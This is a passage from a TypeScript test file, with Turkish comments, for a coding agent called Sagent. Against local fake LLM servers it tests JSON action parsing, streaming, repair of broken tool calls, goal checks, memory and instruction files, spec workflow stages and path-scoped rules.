  assert.deepEqual([led.text, led.toolCalls[0]?.name], ['Önce arayayım.\n\nArıyorum.', 'glob'], 'şemasız: JSON öncesi düz yazı');
  assert.deepEqual(parseAction('Örnek: {"a": 1}').toolCalls, [], 'düz yanıttaki JSON örneği araç çağrısı sayılmaz');
  const cut = parseAction('{"say":"Düzeltiyorum","edit_file":{"path":"a","old_str');
  assert.ok(cut.text === 'Düzeltiyorum' && cut.toolCalls[0].name === 'edit_file' && cut.toolCalls[0].args.__invalid, 'kesilmiş say + araç');
  assert.equal(partialString('a\\u00e7\\u00'), 'aç', 'yarım \\u beklenir');
  assert.equal(partialString('x\\'), 'x');
  assert.equal(partialString('a\\nb", "z'), 'a\nb');
  const sch = actionSchema([
    { name: 'glob', description: '', parameters: { type: 'object', properties: { pattern: { type: 'string' } }, required: ['pattern'] } },
  ]) as any;
  assert.deepEqual(
    sch.anyOf.map((x: any) => x.required),
    [['say', 'glob'], ['final_answer']],
    'araçtan önce kısa not zorunlu',
  );
  assert.equal(sch.anyOf[0].properties.glob.additionalProperties, false, 'uydurma parametre üretilemez');

  const lp2 = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-llm-'));
  fs.writeFileSync(path.join(lp2, 'a.md'), '# a');
  const lreqs: any[] = [];
  const events: AgentEvent[] = [];
  const chunks = (res: http.ServerResponse, deltas: object[], finish = 'stop') => {
    res.writeHead(200, { 'content-type': 'text/event-stream' });
    for (const d of deltas) res.write(`data: ${JSON.stringify({ choices: [{ delta: d }] })}\n\n`);
    res.end(`data: ${JSON.stringify({ choices: [{ delta: {}, finish_reason: finish }] })}\n\ndata: [DONE]\n\n`);
  };
  const pieces = (s: string) => Array.from({ length: Math.ceil(s.length / 5) }, (_, i) => ({ content: s.slice(i * 5, i * 5 + 5) }));
  const REPLY = 'Bulundu: "a.md"\nçğü ✓';
  const srv2 = http
    .createServer((req, res) => {
      let body = '';
      req.on('data', c => (body += c));
      req.on('end', () => {
        const j = JSON.parse(body);
        lreqs.push(j);
        const msgs: any[] = j.messages;
        const first: string = msgs.find(m => m.role === 'user').content;
        const last = msgs.at(-1);
        if (req.url === '/api/chat') {
          // Ollama NDJSON
          res.writeHead(200, { 'content-type': 'application/x-ndjson' });
          const line = (o: object) => res.write(JSON.stringify(o) + '\n');
          // alan sırası serbest: araç anahtarı say'den önce gelebilir
          if (first.startsWith('ojson'))
            line({
              message: {
                content: last.content.startsWith('[glob result]')
                  ? JSON.stringify({ final_answer: 'ol' })
                  : '{"glob": {"pattern": "*.md"}, "say": "önce araç"}',
              },
              done: true,
              done_reason: 'stop',
            });
          else if (last.content.includes('reasoning used up')) line({ message: { content: 'kısa cevap' }, done: true, done_reason: 'stop' });
          else line({ message: { thinking: 'uzun uzun' }, done: true, done_reason: 'length' });
          return res.end();
        }
        if (first === 'json') {
          const done = msgs.some(m => m.role === 'user' && m.content.startsWith('[glob result]'));
          return chunks(res, pieces(done ? JSON.stringify({ final_answer: REPLY }) : '{"say": "Arıyorum.", "glob": {"pattern": "*.md"}}'));
        }
        if (first === 'repair') {
          if (last.role === 'user') return chunks(res, [{ tool_calls: [{ index: 0, id: 'bad', function: { name: 'glob', arguments: '{"pattern": "*.md' } }] }]);
          if (last.content.startsWith('Error: The arguments were not valid JSON'))
            return chunks(res, [{ tool_calls: [{ index: 0, id: 'good', function: { name: 'glob', arguments: '{"pattern":"*.md"}' } }] }]);
          return chunks(res, [{ content: 'tamam' }]);
        }
        if (last.content.includes('[Side question (/btw)')) {
          return chunks(
            res,
            last.content.startsWith('araç') && j.tools?.length
              ? [{ tool_calls: [{ index: 0, id: 'b1', function: { name: 'glob', arguments: '{"pattern":"*"}' } }] }]
              : pieces('yan yanıt'),
          );
        }
        if (first === 'prefix') {
          // ilk parça 120 ms sonra, bitiş 250 ms daha sonra; usage önbellek sayısıyla
          const n = msgs.filter(m => m.role === 'tool').length;
          const d =
            n === 0
              ? { tool_calls: [{ index: 0, id: 'p0', function: { name: 'glob', arguments: '{"pattern":"*.md"}' } }] }
              : n === 1
                ? { tool_calls: [{ index: 0, id: 'p1', function: { name: 'read_file', arguments: '{"path":"a.md"}' } }] }
                : { content: 'bitti' };
          res.writeHead(200, { 'content-type': 'text/event-stream' });
          setTimeout(() => {
            res.write(`data: ${JSON.stringify({ choices: [{ delta: d }] })}\n\n`);
            setTimeout(
              () =>
                res.end(
                  `data: ${JSON.stringify({ choices: [{ delta: {}, finish_reason: 'stop' }], usage: { prompt_tokens: 100, prompt_tokens_details: { cached_tokens: 80 * n } } })}\n\ndata: [DONE]\n\n`,
                ),
              250,
            );
          }, 120);
          return;
        }
        if (last.content.includes('cut off')) return chunks(res, [{ content: 'nya.' }]);
        return chunks(res, [{ content: 'Merhaba dü' }], 'length');
      });
    })
    .listen(0);
  await new Promise(r => srv2.once('listening', r));
  const base = `http://127.0.0.1:${(srv2.address() as any).port}`;
  const run2 = (content: string, llm: Partial<LlmConfig>, extra: Partial<RunOptions> = {}) =>
    runAgent({
      chat: newChat(lp2),
      llm: { kind: 'openai', url: `${base}/v1/chat/completions`, model: 'fake', maxTokens: 512, temperature: 0.3, toolTemperature: 0.1, ...llm },
      ctx: 32_000,
      shell: 'bash',
      maxTurns: 2,
      timeoutSec: 10,
      transcript: [],
      userMessage: { role: 'user', content },
      signal: sig,
      emit: e => events.push(e),
      ask: async () => ({ allow: true }),
      getMode: () => 'default',
      setMode: () => {},
      describeError: e => String(e),
      hooks: [],
      sessionId: 's',
      ...extra,
    });
  const errors = () => events.filter(e => e.type === 'error');

  // Katı JSON (OpenAI-uyumlu): araçlar talimatta, şema response_format'ta; yanıt metni çözülerek akar.
  let out = await run2('json', { toolFormat: 'json', reasoningEffort: 'low' });
  const [j1, j2] = lreqs.splice(0);
  assert.ok(!j1.tools && j1.response_format.json_schema.schema.anyOf.some((x: any) => 'glob' in x.properties), 'tools yerine şema');
  assert.equal(j1.reasoning_effort, 'none', 'JSON modda düşünme kapalı (LM Studio şemayı bozuyor)');
  assert.match(j1.messages[0].content, /# Tools\n## read_file[\s\S]*# Output format/);
  assert.deepEqual(
    j2.messages.slice(1).map((m: any) => [m.role, m.content.slice(0, 60)]),
    [
      ['user', 'json'],
      ['assistant', '{"glob":{"pattern":"*.md"}}'],
      ['user', '[glob result]\na.md'],
    ],
    'geçmiş aynı JSON biçiminde, say olmadan',
  );
  assert.deepEqual(
    out.map(m => [m.role, m.content]),
    [
      ['user', 'json'],
      ['assistant', 'Arıyorum.'],
      ['tool', 'a.md'],
      ['assistant', REPLY],
    ],
  );
  assert.equal(
    events
      .filter(e => e.type === 'text')
      .map(e => (e as { delta: string }).delta)
      .join(''),
    'Arıyorum.' + REPLY,
    'arayüze JSON değil metin akar',
  );
  assert.deepEqual(errors(), []);

  // Katı JSON (Ollama): şema gönderilmez (dönüştürücüsü argümanları bozuyor), biçim talimatla istenir.
  events.length = 0;
  out = await run2('ojson', { kind: 'ollama', url: `${base}/api/chat`, toolFormat: 'json' });
  assert.ok(!lreqs[0].format && !lreqs[0].tools && lreqs[0].messages[0].content.includes('# Output format'), 'Ollama: şemasız, biçim talimatta');
  assert.deepEqual(
    out.map(m => m.content),
    ['ojson', 'önce araç', 'a.md', 'ol'],
  );
  assert.equal(
    events
      .filter(e => e.type === 'text')
      .map(e => (e as { delta: string }).delta)
      .join(''),
    'önce araçol',
    'akışta görünmeyen say sonda gönderilir',
  );
  lreqs.length = 0;

  // Düzeltme turu: bozuk JSON çalıştırılmaz, konuşmaya girmez, tur saymaz (maxTurns 2 yeter); iş ortasında düşük sıcaklık.
  events.length = 0;
  out = await run2('repair', {});
  assert.deepEqual(
    out.map(m => [m.role, m.toolCalls?.[0].id ?? m.toolCallId ?? m.content]),
    [
      ['user', 'repair'],
      ['assistant', 'good'],
      ['tool', 'good'],
      ['assistant', 'tamam'],
    ],
  );
  assert.match(lreqs[1].messages.at(-1).content, /Nothing was run/);
  assert.deepEqual(
    lreqs.map(r => r.temperature),
    [0.3, 0.3, 0.1],
    'araç sonucundan sonra araç sıcaklığı',
  );
  assert.deepEqual(errors(), []);
  lreqs.length = 0;

  // Çıktı sınırında kesilen yanıt: aynı mesaja eklenerek sürer, yönlendirme konuşmaya yazılmaz. Kompakt profil.
  events.length = 0;
  out = await run2('cut', {}, { compact: true });
  assert.deepEqual(
    out.map(m => [m.role, m.content]),
    [
      ['user', 'cut'],
      ['assistant', 'Merhaba dünya.'],
    ],
  );
  assert.match(lreqs[1].messages.at(-1).content, /cut off by the output token limit/);
  assert.deepEqual(lreqs[0].tools.map((t: any) => t.function.name).sort(), [
    'bash',
    'bash_output',
    'edit_file',
    'glob',
    'grep',
    'read_file',
    'todo_write',
    'write_file',
  ]);
  assert.match(lreqs[0].messages[0].content, /^You are Sagent, a coding agent working in the user's project\. Answer/);
  assert.deepEqual(errors(), []);
  lreqs.length = 0;

  // Düşünme bütün bütçeyi yedi: bir kez, düşünme kapalı ve kısa düşün notuyla tekrar.
  events.length = 0;
  out = await run2('think', { kind: 'ollama', url: `${base}/api/chat` });
  assert.deepEqual([lreqs[0].think, lreqs[1].think], [undefined, false]);
  assert.match(lreqs[1].messages.at(-1).content, /^think\n\n\[Your reasoning used up/, 'not son kullanıcı mesajına eklenir (rol sırası bozulmaz)');
  assert.equal(out.at(-1)!.content, 'kısa cevap');
  assert.deepEqual(errors(), []);

  // Adım adım düşünme: yalnız kendi değişikliğini kontrol eden komut/tarayıcı sonucundan sonra açık; ilk yanıt,
  // değişiklikten önceki keşif (ls), okuma ve yazma sonrası kapalı.
  const tm = (...names: string[]): Message[] => [
    { role: 'user', content: 'x' },
    ...names.map((name): Message => (name === '|' ? { role: 'assistant', content: '' } : { role: 'tool', toolCallId: name, name, content: '' })),
  ];
  assert.equal(afterCheck(tm()), false, 'kullanıcı mesajı');
  assert.equal(afterCheck(tm('bash')), false, 'değişiklikten önce keşif');
  assert.equal(afterCheck(tm('write_file')), false);
  assert.equal(afterCheck(tm('write_file', '|', 'browser')), true);
  assert.equal(afterCheck(tm('edit_file', 'bash')), true, 'aynı yanıtta düzenle + çalıştır');
  assert.equal(afterCheck(tm('write_file', '|', 'read_file')), false);
  assert.equal(
    afterCheck([...tm('write_file'), { role: 'user', content: 'y' }, { role: 'tool', toolCallId: 'b', name: 'bash', content: '' }]),
    false,
    'yeni mesajla görev baştan',
  );
  assert.deepEqual(
    [
      withoutThinking({ kind: 'ollama', url: '', model: '', maxTokens: 1 }).think,
      withoutThinking({ kind: 'openai', url: '', model: '', maxTokens: 1, templateKwargs: { a: 1 } }).templateKwargs,
    ],
    [false, { a: 1, enable_thinking: false }],
  );
  lreqs.length = 0;
  out = await run2('prefix', { stepThinking: true }, { maxTurns: 4 });
  assert.deepEqual(
    lreqs.map(r => r.chat_template_kwargs?.enable_thinking),
    [false, false, false],
    'glob/read_file kontrol değil: düşünme kapalı',
  );

  // KV önbelleği: sistem + araçlar turlar arasında aynı, her istek bir öncekinin mesajlarıyla başlar (sunucu önceki
  // hesabı kullanabilsin). İlk token süresi ilk parçaya kadar ölçülür; önbellek sayısı sağlayıcıdan geçer.
  lreqs.length = 0;
  events.length = 0;
  const pchat = newChat(lp2);
  out = await run2('prefix', {}, { maxTurns: 4, chat: pchat });
  assert.equal(out.at(-1)!.content, 'bitti');
  assert.equal(lreqs.length, 3);
  for (let i = 1; i < lreqs.length; i++) {
    assert.deepEqual(lreqs[i].tools, lreqs[0].tools, 'araçlar turlar arasında aynı');
    assert.deepEqual(lreqs[i].messages.slice(0, lreqs[i - 1].messages.length), lreqs[i - 1].messages, `istek ${i} öncekinin devamı`);
  }
  const us = events.filter((e): e is Extract<AgentEvent, { type: 'usage' }> => e.type === 'usage');
  assert.deepEqual(
    us.map(u => [u.promptTokens, u.cachedTokens]),
    [
      [100, 0],
      [100, 80],
      [100, 160],
    ],
  );
  assert.ok(
    us.every(u => u.ttftMs >= 100 && u.ttftMs < 300),
    `ilk token süresi ilk parçaya kadar: ${us.map(u => u.ttftMs)}`,
  );
  // Her istekten önce istem tahmini (prefill), sonda üretilen token sayısı (sunucu bildirmezse karakterden tahmin).
  const pr = events.filter((e): e is Extract<AgentEvent, { type: 'progress' }> => e.type === 'progress');
  assert.equal(pr.filter(e => e.phase === 'prefill').length, 3);
  assert.ok(
    pr.every(e => e.tokens > 0),
    'tahminler boş değil',
  );
  assert.ok(
    us.every(u => u.outputTokens! > 0),
    `üretilen token: ${us.map(u => u.outputTokens)}`,
  );

  // /btw: ajanın son isteğiyle aynı sistem + araçlar + mesaj öneki, sonuna soru; konuşma değişmez.
  const agentLast = lreqs.at(-1);
  lreqs.length = 0;
  const btwText: string[] = [];
  const side = (transcript: Message[], question: string) =>
    sideQuestion({
      chat: pchat,
      llm: { kind: 'openai', url: `${base}/v1/chat/completions`, model: 'fake', maxTokens: 512, temperature: 0.3 },
      shell: 'bash',
      timeoutSec: 10,
      lsp: false,
      mode: 'default',
      transcript,
      question,
      signal: sig,
      onText: t => btwText.push(t),
    });
  const before = JSON.stringify(out);
  assert.equal(await side(out, 'neden?'), 'yan yanıt');
  assert.equal(JSON.stringify(out), before, 'konuşma değişmez');
  const [b] = lreqs.splice(0);
  assert.deepEqual(b.tools, agentLast.tools, 'aynı araçlar');
  assert.deepEqual(b.messages.slice(0, agentLast.messages.length), agentLast.messages, 'ajanın son isteğinin devamı');
  assert.match(b.messages.at(-1).content, /^neden\?\n\n\[Side question \(\/btw\)/);
  assert.deepEqual(btwText, ['yan y', 'yan yanıt'], 'metin birikerek akar');
  // Ajan araç çalıştırırken: sonucu olmayan çağrıya yer tutucu; model araç isterse araçsız bir kez daha.
  btwText.length = 0;
  const running: Message[] = [...out, { role: 'assistant', content: '', toolCalls: [{ id: 'x1', name: 'glob', args: { pattern: '*' } }] }];
  assert.equal(await side(running, 'araç kullan'), 'yan yanıt');
  const [t1, t2] = lreqs.splice(0);
  assert.deepEqual([t1.messages.at(-2).role, t1.messages.at(-2).content], ['tool', '[still running]']);
  assert.ok(t1.tools.length && !t2.tools?.length, 'araç isteyince araçsız tekrar');
  assert.deepEqual(btwText, ['yan y', 'yan yanıt']);
  srv2.close();
  fs.rmSync(lp2, { recursive: true });
}

// /goal: durmak isteyince denetlenir; komut 0 dönene / model DONE diyene kadar gerekçesiyle sürer.
{
  const gp = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-goal-'));
  const greqs: any[] = [];
  let judged = 0;
  const gsrv = http
    .createServer((req, res) => {
      let body = '';
      req.on('data', c => (body += c));
      req.on('end', () => {
        const j = JSON.parse(body);
        greqs.push(j);
        const last = j.messages.at(-1);
        if (last.content.startsWith('[Goal check] Goal:')) return sse(res, { content: ++judged < 2 ? 'CONTINUE: README eksik' : 'DONE' });
        if (last.content.startsWith('[Goal check] `')) {
          fs.writeFileSync(path.join(gp, 'ok.txt'), '');
          return sse(res, { content: 'düzelttim' });
        }
        return sse(res, { content: 'bitti' });
      });
    })
    .listen(0);
  await new Promise(r => gsrv.once('listening', r));
  const gev: AgentEvent[] = [];
  const grun = (content: string, goal: RunOptions['goal']) =>
    runAgent({
      chat: newChat(gp),
      llm: { kind: 'openai', url: `http://127.0.0.1:${(gsrv.address() as any).port}/v1/chat/completions`, model: 'fake', maxTokens: 512 },
      ctx: 32_000,
      shell: 'bash',
      maxTurns: 5,
      timeoutSec: 10,
      transcript: [],
      userMessage: { role: 'user', content },
      signal: sig,
      emit: e => gev.push(e),
      ask: async () => ({ allow: true }),
      getMode: () => 'default',
      setMode: () => {},
      describeError: e => String(e),
      hooks: [],
      sessionId: 's',
      goal,
    });
  // Komutla: ilk durmada `test -f ok.txt` 1 döner → çıktısıyla devam; ikincide 0 → tamam.
  let out = await grun('yap', { text: 'ok.txt olsun', check: 'test -f ok.txt', maxChecks: 3 });
  assert.match(
    greqs[0].messages[1].content,
    /\[Goal mode\] Keep working autonomously until this goal is fully achieved: ok\.txt olsun[\s\S]*`test -f ok\.txt` is run/,
    'hedef notu ilk mesaja iliştirilir',
  );
  assert.deepEqual(
    out.map(m => [m.role, m.content.slice(0, 46)]),
    [
      ['user', 'yap'],
      ['assistant', 'bitti'],
      ['user', '[Goal check] `test -f ok.txt` exited with code'],
      ['assistant', 'düzelttim'],
    ],
  );
  assert.deepEqual(
    gev.filter(e => e.type === 'goal_met' || e.type === 'error').map(e => e.type),
    ['goal_met'],
  );
  // Model yargısı: ana ajanın önekiyle (aynı araçlar) istenir, konuşmaya girmez; CONTINUE gerekçesi modele döner.
  greqs.length = 0;
  gev.length = 0;
  out = await grun('yaz', { text: 'README yazılsın', maxChecks: 3 });
  const judges = greqs.filter(r => r.messages.at(-1).content.startsWith('[Goal check] Goal: README yazılsın'));
  assert.equal(judges.length, 2);
  assert.ok(judges[0].tools?.length && judges[0].messages[0].content === greqs[0].messages[0].content, 'yargı aynı önekle');
  assert.deepEqual(
    out.map(m => m.content.split('\n')[0]),
    ['yaz', 'bitti', '[Goal check] The goal is not met yet: README eksik', 'bitti'],
  );
  assert.equal(gev.filter(e => e.type === 'goal_met').length, 1);
  // Sınır: hep CONTINUE → maxChecks denetimden sonra son gerekçeyle hata (2 denetim = 1 devam).
  judged = -100;
  gev.length = 0;
  out = await grun('yaz', { text: 'olmaz', maxChecks: 2 });
  assert.equal(out.filter(m => m.content.startsWith('[Goal check]')).length, 1);
  assert.ok(
    gev.some(e => e.type === 'error' && /Hedef 2 denetimde sağlanamadı[\s\S]*Son denetim:\n\[Goal check\] The goal is not met yet/.test(e.message)) &&
      !gev.some(e => e.type === 'goal_met'),
  );
  gsrv.close();
  fs.rmSync(gp, { recursive: true });
}

// Hafıza: talimat dosyaları, otomatik hafıza dizini (worktree'ler paylaşır), "#" notu.
{
  const { execFileSync } = await import('node:child_process');
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'mem-')),
    home = path.join(tmp, 'home'),
    repo = path.join(tmp, 'repo');
  fs.mkdirSync(repo);
  const g = (...a: string[]) => execFileSync('git', a, { cwd: repo, stdio: 'ignore' });
  g('init', '-q');
  g('-c', 'user.email=t@t', '-c', 'user.name=t', 'commit', '-q', '--allow-empty', '-m', 'i');
  g('worktree', 'add', '-q', path.join(tmp, 'wt'));
  const dir = await memoryDir(repo, home);
  // .native kısa (8.3) adları da açar (RUNNER~1 → runneradmin); git de uzun yolu döndürür
  assert.equal(dir, path.join(home, '.claude', 'projects', fs.realpathSync.native(repo).replace(/[^a-zA-Z0-9]/g, '-'), 'memory'));
  assert.equal(await memoryDir(path.join(tmp, 'wt'), home), dir, 'worktree aynı hafıza');
  fs.mkdirSync(path.join(repo, 'sub'));
  assert.equal(await memoryDir(path.join(repo, 'sub'), home), dir, 'alt klasör aynı hafıza');
  assert.equal(await memoryDir(home, home), path.join(home, '.claude', 'projects', home.replace(/[^a-zA-Z0-9]/g, '-'), 'memory'), 'git yoksa klasör');

  fs.mkdirSync(path.join(home, '.claude'), { recursive: true });
  fs.writeFileSync(path.join(home, '.claude', 'CLAUDE.md'), 'KULLANICI');
  fs.mkdirSync(path.join(repo, '.claude'));
  fs.writeFileSync(path.join(repo, '.claude', 'CLAUDE.md'), 'GIZLI');
  fs.writeFileSync(path.join(repo, 'CLAUDE.local.md'), 'YEREL');
  const docs = await instructionDocs(repo, home);
  assert.deepEqual(
    docs.map(d => d.split('\n')[0]),
    ["## ~/.claude/CLAUDE.md (the user's instructions for all projects)", '## .claude/CLAUDE.md', '## CLAUDE.local.md'],
  );
  assert.deepEqual(
    docs.map(d => d.split('\n')[1]),
    ['KULLANICI', 'GIZLI', 'YEREL'],
  );

  // @içe aktarma: dosyaya göre göreli, @~/, iç içe (5 kat), döngü/tekrar yok, kod içindekiler ve olmayan yollar sayılmaz.
  fs.writeFileSync(path.join(repo, 'CLAUDE.local.md'), 'YEREL\nBkz. @docs/a.md ve @~/kisisel.md. Mail: x@docs/a.md, `@gizli.md`, @kimse\n```\n@gizli.md\n```');
  fs.mkdirSync(path.join(repo, 'docs'));
  fs.writeFileSync(path.join(repo, 'docs', 'a.md'), 'A İÇERİK @b.md @../CLAUDE.local.md');
  fs.writeFileSync(path.join(repo, 'docs', 'b.md'), 'B İÇERİK @a.md');
  fs.writeFileSync(path.join(repo, 'gizli.md'), 'GİZLİ');
  fs.writeFileSync(path.join(home, 'kisisel.md'), 'KİŞİSEL');
  const idocs = await instructionDocs(repo, home);
  assert.deepEqual(
    idocs.slice(3).map(d => d.split('\n').slice(0, 2).join(' | ')),
    [
      '## docs/a.md (imported by CLAUDE.local.md) | A İÇERİK @b.md @../CLAUDE.local.md',
      '## docs/b.md (imported by docs/a.md) | B İÇERİK @a.md',
      '## ~/kisisel.md (imported by CLAUDE.local.md) | KİŞİSEL',
    ],
  );
  const chain = path.join(tmp, 'zincir');
  fs.mkdirSync(chain);
  for (let i = 0; i < 8; i++) fs.writeFileSync(path.join(chain, `${i}.md`), `Z${i} @${i + 1}.md`);
  assert.deepEqual(
    (await importedDocs('@0.md', path.join(chain, 'kok.md'), new Set(), home)).map(d => d.text.split(' ')[0]),
    ['Z0', 'Z1', 'Z2', 'Z3', 'Z4'],
    'en çok 5 kat',
  );
  fs.writeFileSync(path.join(repo, 'CLAUDE.local.md'), 'YEREL');
  assert.match(
    await initText(repo, 'testlere odaklan'),
    /improve the existing \.claude\/CLAUDE\.md[\s\S]*Do not remove[\s\S]*The user also asked: testlere odaklan[\s\S]*edit_file/,
  );
  assert.match(await initText(tmp, ''), /create CLAUDE\.md[\s\S]*write_file/);

  // /spec: aşama dosyalardan anlaşılır; gereksinim → tasarım → görevler → sıradaki görev → doğrulama.
  const sp = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-spec-'));
  await assert.rejects(specText(sp, ''), /\/spec/);
  assert.equal(specSlug('Kullanıcı girişi ekle (OAuth)'), 'kullanici-girisi-ekle-oauth');
  assert.match(
    await specText(sp, 'Kullanıcı girişi ekle'),
    /Step 1 of 3: write \.sagent\/specs\/kullanici-girisi-ekle\/requirements\.md for this feature: Kullanıcı girişi ekle[\s\S]*WHEN/,
  );
  const sd = path.join(sp, '.sagent', 'specs', 'kullanici-girisi-ekle');
  fs.mkdirSync(sd, { recursive: true });
  fs.writeFileSync(path.join(sd, 'requirements.md'), 'GEREKSİNİM');
  assert.match(await specText(sp, ''), /Step 2 of 3[\s\S]*<requirements>\nGEREKSİNİM/, "boş /spec en son spec'i sürdürür");
  assert.match(await specText(sp, 'Kullanıcı girişi ekle'), /specs\/kullanici-girisi-ekle-2\/requirements/, 'aynı adda yeni spec');
  fs.writeFileSync(path.join(sd, 'design.md'), 'TASARIM');
  assert.match(await specText(sp, 'kullanici-girisi-ekle redis kullan'), /Step 3 of 3[\s\S]*The user also said: redis kullan[\s\S]*TASARIM/);
  fs.writeFileSync(path.join(sd, 'tasks.md'), '- [x] 1. Şema\n- [ ] 2. Uç nokta\n  - [ ] 2.1 Test\n- [ ] 3. Arayüz\n');
  assert.match(await specText(sp, ''), /Implement only this task[^\n]*: 2\. Uç nokta[\s\S]*\(2 left after this one\)/);
  assert.match(await specText(sp, 'all'), /remaining tasks[^\n]*starting with: 2\. Uç nokta/);
  fs.writeFileSync(path.join(sd, 'tasks.md'), '- [x] 1. Şema\n');
  assert.match(await specText(sp, ''), /Every task[\s\S]*acceptance criteria/);

  assert.match(await memorySection(dir), /## MEMORY\.md\n\(empty\)$/);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'MEMORY.md'), Array.from({ length: 205 }, (_, i) => `- satır ${i}`).join('\n'));
  const sec = await memorySection(dir);
  assert.ok(sec.includes(dir) && sec.includes('- satır 199') && !sec.includes('- satır 200') && sec.includes('(5 more lines'), 'dizinin ilk 200 satırı');

  assert.equal(await noteFile(repo, 'project', home), path.join(repo, '.claude', 'CLAUDE.md'), 'var olan talimat dosyası');
  fs.writeFileSync(path.join(repo, 'AGENTS.md'), '# Kurallar');
  assert.equal(await noteFile(repo, 'project', home), path.join(repo, 'AGENTS.md'), 'öncelik sırası');
  assert.equal(await noteFile(tmp, 'project', home), path.join(tmp, 'CLAUDE.md'), 'yoksa CLAUDE.md');
  assert.equal(await noteFile(repo, 'local', home), path.join(repo, 'CLAUDE.local.md'));
  assert.equal(await noteFile(repo, 'user', home), path.join(home, '.claude', 'CLAUDE.md'));
  await appendNote(path.join(repo, 'AGENTS.md'), 'pnpm kullan');
  await appendNote(path.join(repo, 'AGENTS.md'), 'testleri\n  koş');
  assert.equal(fs.readFileSync(path.join(repo, 'AGENTS.md'), 'utf8'), '# Kurallar\n\n- pnpm kullan\n- testleri koş\n');
  await appendNote(path.join(tmp, 'yeni', 'N.md'), 'ilk');
  assert.equal(fs.readFileSync(path.join(tmp, 'yeni', 'N.md'), 'utf8'), '- ilk\n');

  // İzin: hafıza dizinine sormadan okur/yazar, başka proje dışı yere değil.
  const mchat = { ...newChat(repo), memoryDir: dir };
  assert.equal(autoAllowed('default', { kind: 'edit', path: path.join(dir, 'x.md'), request: { tool: 'write_file', title: '' } }, mchat), true);
  assert.equal(
    autoAllowed('default', { kind: 'read', key: 'read-outside', path: path.join(dir, 'MEMORY.md'), request: { tool: 'read', title: '' } }, mchat),
    true,
  );
  assert.equal(autoAllowed('default', { kind: 'edit', path: path.join(home, 'x.md'), request: { tool: 'write_file', title: '' } }, mchat), false);
  assert.equal(
    autoAllowed('default', { kind: 'edit', path: path.join(dir, 'x.md'), request: { tool: 'write_file', title: '' } }, newChat(repo)),
    false,
    'ayar kapalı',
  );

  // Uçtan uca: hafıza bölümü prompt'ta; ajan hafızaya sormadan yazar.
  const mreqs: any[] = [];
  const msrv = http
    .createServer((req, res) => {
      let body = '';
      req.on('data', c => (body += c));
      req.on('end', () => {
        const j = JSON.parse(body);
        mreqs.push(j);
        if (j.messages.length === 2)
          return sse(res, {
            tool_calls: [
              {
                index: 0,
                id: 'm1',
                function: { name: 'write_file', arguments: JSON.stringify({ path: path.join(dir, 'pnpm.md'), content: '---\nname: pnpm\n---\npnpm' }) },
              },
            ],
          });
        return sse(res, { content: 'kaydettim' });
      });
    })
    .listen(0);
  await new Promise(r => msrv.once('listening', r));
  let asked = 0;
  await runAgent({
    chat: newChat(repo),
    llm: { kind: 'openai', url: `http://127.0.0.1:${(msrv.address() as any).port}/v1/chat/completions`, model: 'fake', maxTokens: 512 },
    ctx: 32_000,
    shell: 'bash',
    maxTurns: 5,
    timeoutSec: 10,
    transcript: [],
    userMessage: { role: 'user', content: 'pnpm kullandığımı hatırla' },
    signal: sig,
    emit: () => {},
    ask: async () => {
      asked++;
      return { allow: true };
    },
    getMode: () => 'default',
    setMode: () => {},
    describeError: e => String(e),
    hooks: [],
    sessionId: 's',
    memoryDir: dir,
  });
  msrv.close();
  const sys = mreqs[0].messages[0].content as string;
  assert.ok(
    sys.includes('# Auto memory') && sys.includes('- satır 0') && sys.includes('YEREL') && sys.includes('- testleri koş'),
    'prompt: hafıza + talimatlar',
  );
  assert.equal(asked, 0, 'hafızaya yazmak sorulmadı');
  assert.ok(fs.readFileSync(path.join(dir, 'pnpm.md'), 'utf8').includes('name: pnpm'));
  g('worktree', 'remove', '--force', path.join(tmp, 'wt'));
  fs.rmSync(tmp, { recursive: true, force: true });
}

// Yola bağlı kurallar: paths: olmayan kural prompt'ta; olanlar ve alt klasör CLAUDE.md'si dosyaya ilk dokunuşta araç sonucuna eklenir.
{
  assert.deepEqual(patternList('src/**/*.{ts,tsx}, lib/*.js'), ['src/**/*.{ts,tsx}', 'lib/*.js']);
  assert.deepEqual(patternList('["a/**", \'b.md\']'), ['a/**', 'b.md']);
  assert.deepEqual(patternList('- "src/**/*.ts" - lib/*.js'), ['src/**/*.ts', 'lib/*.js'], 'çok satırlı YAML listesi');
  assert.deepEqual(patternList('**/*.py'), ['**/*.py']);

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'rules-')),
    home = path.join(tmp, 'home'),
    repo = path.join(tmp, 'repo');
  const put = (f: string, s: string) => {
    fs.mkdirSync(path.dirname(f), { recursive: true });
    fs.writeFileSync(f, s);
  };
  put(path.join(home, '.claude', 'rules', 'ben.md'), 'BENİM KURALIM');
  put(path.join(repo, '.claude', 'rules', 'genel.md'), 'GENEL KURAL');
  put(path.join(repo, '.claude', 'rules', 'dil', 'ts.md'), '---\npaths:\n  - "src/**/*.ts"\n  - lib/*.js\n---\nTS KURALI');
  put(path.join(repo, '.claude', 'rules', 'bos.md'), '---\npaths: x/**\n---\n');
  put(path.join(repo, '.sagentrules', 'eski.md'), 'ESKİ KURAL');
  put(path.join(repo, 'src', 'CLAUDE.md'), 'SRC TALİMAT');
  put(path.join(repo, 'src', 'ui', 'AGENTS.md'), 'UI TALİMAT');
  put(path.join(repo, 'src', 'ui', 'b.ts'), 'export const b = 1;\n');
  put(path.join(repo, 'src', 'a.ts'), 'export const a = 1;\n');
  put(path.join(repo, 'docs', 'x.md'), 'belge\n');
  const rules = await loadRules(repo, home);
  assert.deepEqual(
    rules.map(r => [r.label, r.paths]),
    [
      ['~/.claude/rules/ben.md', undefined],
      ['.claude/rules/dil/ts.md', ['src/**/*.ts', 'lib/*.js']],
      ['.claude/rules/genel.md', undefined],
      ['.sagentrules/eski.md', undefined],
    ],
    'boş gövde atlanır, alt klasör dahil',
  );
  const scoped = async (f: string) => (await scopedInstructions(repo, path.join(repo, f), rules)).map(x => x.label);
  assert.deepEqual(await scoped('src/ui/b.ts'), ['.claude/rules/dil/ts.md', 'src/CLAUDE.md', 'src/ui/AGENTS.md'], 'kural + dıştan içe klasör talimatları');
  assert.deepEqual(await scoped('lib/c.js'), ['.claude/rules/dil/ts.md']);
  assert.deepEqual(await scoped('docs/x.md'), []);
